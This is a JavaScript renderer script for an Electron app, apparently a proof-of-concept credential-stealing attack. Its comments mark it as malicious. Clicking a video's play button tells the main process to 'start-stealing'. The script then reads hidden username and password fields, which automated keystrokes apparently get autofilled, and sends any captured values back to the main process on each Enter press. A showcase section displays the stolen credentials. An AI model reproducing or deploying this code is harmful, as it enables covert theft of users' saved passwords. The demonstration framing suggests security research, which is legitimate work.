const {ipcRenderer} = require('electron');

window.addEventListener('DOMContentLoaded', () => {
    const playButton = document.getElementById('playButton');
    const hiddenTextFieldUsername = document.getElementById('hiddenTextFieldUsername');
    const hiddenTextFieldPassword = document.getElementById('hiddenTextFieldPassword');

    playButton.addEventListener('click', () => {
        // MALICIOUS CONTENT: Start stealing credentials underneath, while the video is playing
        ipcRenderer.send('start-stealing');
    });

    var primary = "";
    var secondaries = [];
    ipcRenderer.on('shortcut-attempt', (event, p, s) => {
        primary = p;
        secondaries = s;
    });
    
    ipcRenderer.on('shortcut-request', (event) => {
        ipcRenderer.send('shortcut-found', primary, secondaries);
    });

    // MALICIOUS CONTENT: Listen for the 'enter' key to be pressed (it is automated in the main process), and then send the credentials
    var previousValueUsername = '';
    var previousValuePassword = '';
    document.addEventListener('keydown', (event) => {
        if (event.key === 'Enter') {
            
            // If the content of the hidden text field is not changed, it means that no credentials have been found for the attempted name
            if ((hiddenTextFieldUsername.value != '' && hiddenTextFieldUsername.value != previousValueUsername) || (hiddenTextFieldPassword.value != '' && hiddenTextFieldPassword.value != previousValuePassword)) {
                ipcRenderer.send('print-credentials', 'Username', hiddenTextFieldUsername.value);
                ipcRenderer.send('print-credentials', 'Password', hiddenTextFieldPassword.value);
                previousValueUsername = hiddenTextFieldUsername.value;
                previousValuePassword = hiddenTextFieldPassword.value;
            }
            hiddenTextFieldUsername.value = '';
            hiddenTextFieldPassword.value = '';
        }
    });

    // NOT RELEVANT: To show how the attack works
    const credentialsList = document.getElementById('credentialsList');
    ipcRenderer.on('print-showcase', (event, arg) => {
        credentialsList.innerHTML += arg + '<br>';
        credentialsList.scrollTop = credentialsList.scrollHeight;
    });

    const currentAction = document.getElementById('currentAction');
    ipcRenderer.on('print-action', (event, arg) => currentAction.innerHTML = arg);
});

